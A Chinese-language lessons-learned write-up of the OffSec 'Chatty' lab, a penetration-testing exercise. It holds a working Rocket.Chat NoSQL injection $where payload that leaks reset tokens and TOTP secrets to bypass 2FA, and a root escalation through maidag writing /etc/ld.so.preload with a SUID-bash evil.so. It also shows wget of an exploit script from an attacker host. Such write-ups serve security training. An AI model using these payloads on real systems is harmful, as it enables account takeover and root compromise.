# Chatty Lab — 解題過程與教訓

> 紀錄解 OffSec PG Practice "Chatty" 時遇到的所有問題、錯誤判斷與正確解法，避免日後重蹈覆轍。

---

## 1. Rocket.Chat API 端點選擇錯誤

### 問題
使用 `method.call/getPasswordPolicy` 發送請求，回傳 **401 "You must be logged in"**，無法進行未認證的盲注。

### 原因
`method.call` 是**已認證**端點，需要登入才能使用。

### 正確做法
使用 `method.callAnon/getPasswordPolicy` — 這是**匿名/未認證**端點，不需要登入即可利用 NoSQL 注入。

### 教訓
> Rocket.Chat 的 API 分為 `method.call`（需認證）和 `method.callAnon`（不需認證），攻擊前務必確認使用正確的端點。看 exploit 原始碼時注意 URL path 的差異。

---

## 2. 盲注判斷條件錯誤

### 問題
盲注提取 token 時，所有字元都回傳 `a`，提取結果全是 `aaaaaaaaaa...`。

### 嘗試過的錯誤條件

| 條件 | 問題 |
|------|------|
| `if "toJSON" not in r.text` | 所有回應都包含/不包含 "toJSON"，無法區分 |
| 比較 response length | 成功/失敗的回應長度差異不穩定 |

### 正確條件
```python
if b'Meteor.Error' not in response.content:
    # 匹配成功（$regex 條件為 true）
```

成功的請求不會包含 `Meteor.Error`，失敗的請求會回傳包含 `Meteor.Error` 的錯誤訊息。

### 教訓
> 做盲注前先手動發送一個**確定成功**和一個**確定失敗**的請求，仔細比對回應差異，確認判斷條件的可靠性。不要用模糊的字串（如 "toJSON"）做判斷。

---

## 3. 速率限制（Rate Limiting）導致假陰性

### 問題
盲注間隔設定 0.3 秒，所有請求都回傳 `too-many-requests`。`too-many-requests` 的 response 中 errorType 欄位包含 `Meteor.Error`，導致**所有字元都被判定為失敗**（假陰性）。

### 正確做法
```python
delay = 0.8  # 增加請求間隔

# 加入速率限制偵測和自動重試
if response.status_code == 429 or b'too-many-requests' in response.content:
    time.sleep(3)
    continue  # 重試當前字元
```

### 教訓
> 1. 盲注速度不是越快越好，觸發速率限制會導致結果全部錯誤
> 2. 必須加入 rate limit 偵測邏輯，遇到 429 或 `too-many-requests` 時自動等待並重試
> 3. `too-many-requests` 回應本身包含 `Meteor.Error`，如果不特別處理會和「注入失敗」混淆

---

## 4. Token 過期問題

### 問題
盲注 password reset token 花了太長時間，等到提取完成時 token 已經過期，無法用來重設密碼。

### 正確做法
不要用盲注（`$regex` 逐字元提取），改用 `$where` 注入一次取得完整 token：

```python
# 一次取得完整 token（毫秒級）
payload = '{"$where":"this.username===\'admin\'' \
          '+%26%26+(()=>{+throw+this.services.password.reset.token+})()"}'
```

### 教訓
> 1. 盲注適合時間不敏感的資料（如固定的 TOTP secret）
> 2. 有時效性的資料（如 reset token）需要用更快的方法提取
> 3. 如果目標支援 `$where` 注入，永遠優先使用它而非 `$regex` 盲注

---

## 5. TOTP 2FA 阻擋密碼重設

### 問題
提取 admin reset token 並嘗試重設密碼時，回傳 `totp-required` 錯誤。Admin 帳號啟用了 TOTP 雙因素驗證。

### 正確做法
1. 先用 `$where` 注入提取 TOTP secret
2. 用 `oathtool` 產生當前有效的 TOTP 驗證碼
3. 帶 TOTP code 呼叫 `resetPassword`

```python
import oathtool

# 提取 TOTP secret
secret = extract_via_where("this.services.totp.secret")

# 產生驗證碼
code = oathtool.generate_otp(secret)

# 帶 TOTP 重設密碼
params = [token, new_password, {
    "twoFactorCode": code,
    "twoFactorMethod": "totp"
}]
```

### 教訓
> 1. 遇到 2FA 不代表無解，如果能從 DB 提取 TOTP secret 就能自己產生驗證碼
> 2. `oathtool` Python 套件可以直接從 secret 產生 TOTP code
> 3. TOTP code 有 30 秒有效期，提取 secret 後要盡快使用

---

## 6. 提權方向判斷錯誤

### 嘗試過但失敗的提權方式

| 方式 | 結果 | 原因 |
|------|------|------|
| CVE-2021-3493 (OverlayFS) | 編譯成功但執行無效 | 核心版本不受影響 |
| CVE-2021-4034 (PwnKit) | pkexec 只顯示 help | pkexec 版本不受影響 |
| maidag 寫入 crontab | cron 不執行 | `From` 郵件標頭破壞 cron 語法 |
| maidag 寫入 /etc/passwd | Permission denied | 即使 SUID 也受限 |
| maidag 寫入 /etc/sudoers | sudo 完全損壞 | `From` 標頭造成語法錯誤 |

### 正確方向
maidag CVE-2019-18862 → `/etc/ld.so.preload` → 觸發特權執行

### 教訓
> 1. **不要盲目跑 kernel exploit**，先確認核心版本是否真的受影響
> 2. **maidag 會在寫入內容前加上 `From` 郵件標頭**，所以寫入任何需要嚴格格式的檔案（crontab、sudoers、passwd）都會壞掉
> 3. `/etc/ld.so.preload` 可以容忍格式不完美，是 maidag 寫入的最佳目標
> 4. SUID 列舉時，**非標準路徑**（`/usr/local/sbin/`）的二進制檔最值得調查

---

## 7. ld.so.preload 的 evil.so 沒有觸發

### 問題
用 `getuid() == 0` 作為條件編譯 evil.so，但 SUID 程式載入後沒有執行 payload。

### 原因
SUID 程式的 **real UID** 仍然是執行者（普通使用者），只有 **effective UID** 才是 root。`getuid()` 回傳 real UID，所以條件永遠不成立。

### 正確做法
```c
__attribute__((constructor)) void init() {
    if (geteuid() == 0) {  // 用 geteuid() 不是 getuid()
        system("chmod +s /bin/bash");
    }
}
```

### 教訓
> 在 SUID 提權場景中：
> - `getuid()` = real UID（執行者）
> - `geteuid()` = effective UID（檔案擁有者，即 root）
> - 永遠用 `geteuid()` 來判斷是否有特權

---

## 8. ld.so.preload 觸發方式

### 問題
寫入 `/etc/ld.so.preload` 後，嘗試執行 `su root` 觸發，但沒有效果。exploit.ldpreload.sh 嘗試連線 Postfix（port 25）也失敗。

### 原因
1. 目標沒有安裝 Postfix
2. `su` 可能不會觸發 ld.so.preload 載入（取決於實作）

### 正確做法
從 Kali **SSH 連線**到目標機：

```bash
ssh rocketchat@192.168.58.164
# 密碼隨便輸，認證失敗沒關係
```

SSH daemon（sshd）以 **root 身份**執行，處理新連線時會載入 `/etc/ld.so.preload` 中指定的 shared library。

### 教訓
> 1. ld.so.preload 需要**以 root 身份執行的程式**來觸發
> 2. 常見的觸發方式：Postfix、SSH、cron job
> 3. SSH 是最可靠的觸發方式 — 幾乎所有 Linux 伺服器都有 sshd，且一定以 root 執行
> 4. **不需要成功登入**，只要 sshd fork 新 process 處理連線就會觸發

---

## 9. 檔案傳輸問題

### 問題
在 reverse shell 中用 heredoc（`cat > file << 'EOF'`）傳輸 Python 腳本，行自動換行導致腳本語法錯誤。

### 正確做法
1. 在 Kali 上用 `python3 -m http.server 80` 開啟 HTTP server
2. 在目標機上用 `wget` 或 `curl` 下載檔案

```bash
# Kali
python3 -m http.server 80

# 目標機
wget http://KALI_IP/exploit.sh -O /tmp/exploit.sh
```

### 教訓
> 1. Reverse shell 中不要用 heredoc 傳輸多行腳本，行包裝（line wrapping）會破壞格式
> 2. 用 HTTP server + wget/curl 傳檔最穩定
> 3. 也可以用 `base64` 編碼傳輸：`echo 'BASE64' | base64 -d > file`

---

## 快速檢查清單

以後遇到類似場景時的檢查順序：

### Rocket.Chat / NoSQL 注入
- [ ] 確認使用 `method.callAnon`（不是 `method.call`）
- [ ] 盲注前先確認判斷條件（手動測試成功/失敗回應）
- [ ] 加入 rate limit 偵測和重試邏輯
- [ ] 有 `$where` 注入時優先使用（比 `$regex` 快）
- [ ] 檢查目標是否有 2FA，有的話先提取 TOTP secret

### SUID 提權
- [ ] `find / -perm -4000 2>/dev/null` 找 SUID 二進制檔
- [ ] 重點關注**非標準路徑**（`/usr/local/`、`/opt/`）
- [ ] 確認版本是否有已知 CVE
- [ ] evil.so 用 `geteuid()` 不是 `getuid()`

### ld.so.preload 觸發
- [ ] 優先用 SSH 連線觸發（最可靠）
- [ ] 不需要成功登入，只要觸發 sshd fork
- [ ] 觸發後檢查 `/var/tmp/sh` 或 `/bin/bash` 的 SUID bit
